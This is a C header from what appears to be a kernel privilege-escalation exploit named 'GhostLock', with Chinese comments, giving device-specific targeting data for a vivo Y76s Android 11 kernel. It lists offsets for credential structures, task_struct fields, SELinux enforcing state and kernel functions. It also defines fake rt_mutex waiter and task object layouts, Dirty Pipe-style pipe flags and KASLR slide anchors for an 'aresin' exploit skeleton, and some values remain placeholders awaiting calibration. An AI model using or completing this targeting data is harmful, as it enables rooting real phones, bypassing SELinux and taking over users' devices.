/* target.h — GhostLock (CVE-2026-43499) vivo Y76s (V2156FA / MT6833 / k6833v1_64)
 * Kernel: 4.14.186+ (2025-08-15 runtime), Android 11
 * 来源：vivo Y76s 5.22.1 boot 的 vmlinux 反汇编（config 与运行时逐项 diff=0）
 * 标注：✅=反汇编实证  △=推导  ❓=待运行时校准
 */
#ifndef OFFSET_H
#define OFFSET_H

#define BUILD_VARIANT_LABEL "vivo_y76s_k6833_4.14"
#ifndef BUILD_FINGERPRINT
#define BUILD_FINGERPRINT "vivo/PD2156/PD2156:11/RP1A.200720.012/compiler08301549:user/release-keys"
#define TASK_MM_OFF 0x558
#define MM_PGD_OFF 0x328
#define MM_USERS_OFF 0x50
#define MM_COUNT_OFF 0x54
#define SELINUX_STATE_OFF 0x1e0e36c
#endif

/* 内核链接基址（非 slide）；运行时 = 本值 + slide */
#define KIMAGE_TEXT_BASE 0xffffff8008080000ULL

/* 内存布局（源码公式：VA_BITS=39 → PAGE_OFFSET=0xffffffc000000000） */
#define P0_PAGE_OFFSET 0xffffffc000000000ULL      /* ✅ memory.h 公式 */
#define P0_PHYS_OFFSET 0x40000000ULL              /* ✅ DT memory reg / zoneinfo start_pfn=262144 */
#define P0_KERNEL_PHYS_LOAD 0x40080000ULL         /* ✅ bootimg kernel_addr；Image text_offset=0x80000 */
#define IMAGE_TEXT_OFFSET 0x80000ULL
#define DIRECT_MAP_BASE 0xffffffc000000000ULL     /* ✅ */
#define DIRECT_MAP_END 0xffffffd000000000ULL
#define VMEMMAP_START 0xffffffbffd000000ULL       /* 源码 VMEMMAP_START 推算 */

/* ---- 文本符号偏移（相对 KIMAGE_TEXT_BASE，✅ 反汇编/符号实证） ---- */
#define PREPARE_CREDS_OFF     0x01dd684ULL   /* prepare_creds 0xffffff800825d684 */
#define REMOVE_WAITER_OFF     0x0244048ULL   /* remove_waiter 0xffffff80082c4048 */
#define ADJUST_PRIO_CHAIN_OFF 0x02431c8ULL   /* rt_mutex_adjust_prio_chain 0xffffff80082c31c8 */
#define RT_MUTEX_INIT_WAITER_OFF 0x0243854ULL
#define TTY_LDISC_GET_OFF     0x074218cULL   /* tty_ldisc_get 0xffffff80087c218c */
#define TTY_SET_LDISC_OFF     0x07418b4ULL   /* tty_set_ldisc 0xffffff80087c18b4 */
#define CAP_CAPABLE_OFF       0x05f4c24ULL   /* cap_capable 0xffffff8008674c24 */
#define GET_TASK_CRED_OFF     0x01dd3e4ULL   /* get_task_cred 0xffffff800825d3e4 */
#define __GET_TASK_COMM_OFF   0x03f0b70ULL   /* __get_task_comm 0xffffff8008470b70 */

/* ---- 数据符号（❓ 待运行时校准）---- */
#define TTY_LDISC_ARRAY_OFF   0x297ebd0ULL   /* tty_ldiscs 0xffffff800a9febd0（.bss，✅ boot 内符号） */
#define SELINUX_ENFORCING_OFF 0x01e0e36cULL  /* selinux_state.enforcing（enforcing_setup [base+0x36c]，△） */
#define INIT_TASK_OFF         0x0ULL         /* ❓ KALLSYMS_ALL 未开，需运行时推导 */
#define INIT_CRED_OFF         0x0ULL         /* ❓ */

/* ---- rt_mutex / rt_mutex_waiter（✅ 反汇编 + 与 aresin 交叉一致）---- */
#define WAITER_TREE_ENTRY_OFF     0x00
#define WAITER_PI_TREE_ENTRY_OFF  0x18
#define WAITER_TASK_OFF           0x30
#define WAITER_LOCK_OFF           0x38
#define WAITER_PRIO_OFF           0x40
#define WAITER_DEADLINE_OFF       0x48
#define RT_MUTEX_WAIT_LOCK_OFF    0x00
#define RT_MUTEX_WAITERS_OFF      0x08
#define RT_MUTEX_LEFTMOST_OFF     0x10
#define RT_MUTEX_OWNER_OFF        0x18

/* ---- task_struct（✅ 反汇编）---- */
#define TASK_USAGE_OFF        0x10     /* △ 标准布局（4.14 state0x00/stack0x08/usage0x10） */
#define TASK_PRIO_OFF         0xbc     /* ✅ adjust_prio_chain */
#define TASK_REAL_PARENT_OFF  0x658    /* ✅ __task_pid_nr_ns */
#define TASK_THREAD_PID_OFF   0x698    /* ✅ __task_pid_nr_ns */
#define TASK_COMM_OFF         0x7d8    /* ✅ __get_task_comm */
#define TASK_REAL_CRED_OFF 0x808    /* ✅ get_task_cred 邻接 */
#define TASK_CRED_OFF 0x640    /* ✅ get_task_cred */
#define TASK_COMM_LOCK_OFF    0x8b8    /* ✅ __get_task_comm */
#define TASK_PI_LOCK_OFF      0x8bc    /* ✅ adjust_prio_chain */
#define TASK_PI_WAITERS_OFF   0x8c8    /* ✅ adjust_prio_chain（rb_root_cached） */
#define TASK_PI_TOP_TASK_OFF  0x8d8    /* ✅ 邻接推导 */
#define TASK_PI_BLOCKED_ON_OFF 0x8e0   /* ✅ adjust_prio_chain */
#define TASK_TASK_GROUP_OFF   0x0ULL   /* ❓ 待提取 */

/* ---- cred（✅ cap_capable / get_task_cred）---- */
#define CRED_USAGE_OFF     0x00
#define CRED_UID_OFF       0x04
#define CRED_SECUREBITS_OFF 0x24
#define CRED_CAP_INH_OFF   0x28
#define CRED_CAP_PERM_OFF  0x30
#define CRED_CAP_EFF_OFF   0x38
#define CRED_CAP_BSET_OFF  0x40
#define CRED_CAP_AMB_OFF   0x48
#define CRED_SECURITY_OFF 0x78   /* aresin 实证：commit_creds str xzr,[x20,#0x78] */
#define CRED_SIZE 0xB0     /* ✅ prepare_creds memcpy 长度 */

/* ---- 其余（aresin 骨架需要的占位）---- */
#define ASHMEM_MISC_FOPS_OFF 0x0ULL
#define ASHMEM_FOPS_OFF 0x0ULL
#define COPY_SPLICE_READ_OFF 0x0ULL
#define NOOP_LLSEEK_OFF 0x0ULL
#define KMALLOC_CACHES_OFF 0x0ULL
#define ANON_PIPE_BUF_OPS_OFF 0x0ULL
#define SELINUX_BLOB_SIZES_OFF 0x0ULL
#define SECURITY_HOOK_HEADS_OFF 0x0ULL

/* 假对象布局（页内偏移，aresin 风格；按需调整） */
#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FOPS_OFF 0x1000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

#define TIF_SECCOMP_BIT 11
#define PFA_NO_NEW_PRIVS_BIT 0


/* ---- aresin 骨架所需：计算地址（KIMAGE_TEXT_BASE + 偏移）---- */
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define INIT_CRED (KIMAGE_TEXT_BASE + INIT_CRED_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define SELINUX_BLOB_SIZES (KIMAGE_TEXT_BASE + SELINUX_BLOB_SIZES_OFF)
#define SECURITY_HOOK_HEADS (KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)
#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_SHOW_FDINFO (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define CONFIGFS_BIN_WRITE_ITER (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_OFF)
#define COPY_SPLICE_READ (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define ROOT_TASK_GROUP_OFF 0x0ULL   /* ❓ 待提取 */

/* ---- 假 waiter（aresin 自定义布局，可沿用）---- */
#define WAITER_LOCAL_OFF 0x80
#define WAITER_WAKE_STATE_OFF 0x00
#define WAITER_WW_CTX_OFF 0x00
#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x28
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF 0x50
#define FAKE_WAITER_LOCK_OFF 0x58
#define FAKE_WAITER_WAKE_STATE_OFF 0x60
#define FAKE_WAITER_WW_CTX_OFF 0x68

/* ---- 假 task 字段（用 vivo 的真实 task_struct 偏移）---- */
#define FAKE_TASK_USAGE_OFF       0x10    /* △ 标准 */
#define FAKE_TASK_PRIO_OFF        0xbc    /* ✅ */
#define FAKE_TASK_NORMAL_PRIO_OFF 0xc0    /* △ prio+4（normal_prio 相邻） */
#define FAKE_TASK_TASK_GROUP_OFF  0x0ULL  /* ❓ */
#define FAKE_TASK_PI_LOCK_OFF     0x8bc   /* ✅ */
#define FAKE_TASK_PI_WAITERS_OFF  0x8c8   /* ✅ */
#define FAKE_TASK_PI_TOP_TASK_OFF 0x8d8   /* ✅ 推导 */
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x8e0 /* ✅ */

/* ---- 补充的 task/cred 偏移（aresin 引用）---- */
#define TASK_PID_OFF 0x4A8   /* ❓ 待提取（4.14 task->pid） */
#define TASK_TGID_OFF         0x5cc   /* ❓ = pid+4 */
#define TASK_ATOMIC_FLAGS_OFF 0x590   /* ❓ 待提取 */
#define TASK_TASKS_OFF        0x4c8   /* ❓ 待提取 */
#define TASK_SECCOMP_OFF      0x838   /* ❓ 待提取 */
#define TASK_THREAD_INFO_FLAGS_OFF 0x00
#define MM_OWNER_OFF          1032

#define CRED_CAPS_OFF         0x30    /* ✅ cap_permitted */
#define SELINUX_CRED_BLOB_OFF 0x0
#define SELINUX_CRED_OSID_OFF 0x0
#define SELINUX_CRED_SID_OFF  0x4

#define SECCOMP_MODE_OFF 0x00
#define SECCOMP_FILTER_COUNT_OFF 0x04
#define SECCOMP_FILTER_OFF 0x08
#define CFG_PAGE_OFF 16
#define CFG_NEEDS_READ_FILL_OFF 80
#define CFG_BIN_BUFFER_OFF 88
#define CFG_BIN_BUFFER_SIZE_OFF 96
#define CFG_CB_MAX_SIZE_OFF 100

/* Dirty Pipe 风格 pipe_buffer 标志（4.14 头文件没有，按 aresin 语义补） */
#ifndef PIPE_BUF_FLAG_CAN_MERGE
#define PIPE_BUF_FLAG_CAN_MERGE 0x10
#endif


/* struct page（vmemmap 遍历用；aresin MT6893 为 0x40，vivo 待运行时确认） */
#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_PAGE_TYPE_OFF 0x30
#define VMEMMAP_END_UNUSED 0


#define STRUCT_SLAB_CACHE_OFF 0x30
#define PIPE_BUFFER_SIZE 0x28
#define PIPE_BUFFER_SLOTS 32
/* file_operations（4.14 arm64，aresin 布局） */
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_IOCTL_OFF 0x48
#define FOPS_COMPAT_IOCTL_OFF 0x50
#define FOPS_MMAP_OFF 0x58
#define FOPS_OPEN_OFF 0x68
#define FOPS_RELEASE_OFF 0x78
#define FOPS_SPLICE_READ_OFF 0xc8
#define FOPS_SHOW_FDINFO_OFF 0xe0


/* ---- configfs 函数偏移（❓ 待运行时校准；暂用 0）---- */
#define CONFIGFS_READ_OFF 0x0ULL
#define CONFIGFS_WRITE_OFF 0x0ULL
#define CONFIGFS_READ_ITER_OFF 0x0ULL
#define CONFIGFS_BIN_WRITE_ITER_OFF 0x0ULL

/* ---- slide 锚点（KernelSnitch 用；❓ 待校准）---- */
#define SLIDE_NFULNL_LOGGER_OFF 0x0ULL
#define SLIDE_LOGGERS_0_1_OFF 0x0ULL
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x0ULL
#define SLIDE_SYSCTL_BOOTID_OFF 0x0ULL
#define SLIDE_NFULNL_LOGGER_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_LOGGERS_0_1_IMAGE (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)


#define ASHMEM_IOCTL_OFF 0x0ULL
#define ASHMEM_COMPAT_IOCTL_OFF 0x0ULL
#define ASHMEM_MMAP_OFF 0x0ULL
#define ASHMEM_OPEN_OFF 0x0ULL
#define ASHMEM_RELEASE_OFF 0x0ULL
#define ASHMEM_SHOW_FDINFO_OFF 0x0ULL

#endif /* OFFSET_H */
